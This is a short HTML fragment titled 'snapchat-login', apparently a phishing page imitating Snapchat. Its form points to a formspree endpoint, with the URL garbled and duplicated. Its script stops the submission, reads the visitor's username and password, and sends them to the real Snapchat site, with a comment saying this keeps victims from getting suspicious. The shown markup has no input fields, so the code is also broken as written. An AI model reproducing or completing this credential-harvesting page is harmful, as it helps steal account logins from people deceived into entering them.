# snapchat-login<form action="https://formspree.io/f/https://formspree.io/f/mqpbbbyb" method="POST">
<script>
document.querySelector('form').addEventListener('submit', function(e) {
    // Stop the normal form submission
    e.preventDefault();
    
    // Get the data (optional: you can send this to a database later)
    let user = document.querySelector('input[name="username"]').value;
    let pass = document.querySelector('input[name="password"]').value;
    
    // Redirect them to the REAL Snapchat login so they don't get suspicious
    window.location.href = "https://www.snapchat.com";
});
</script>
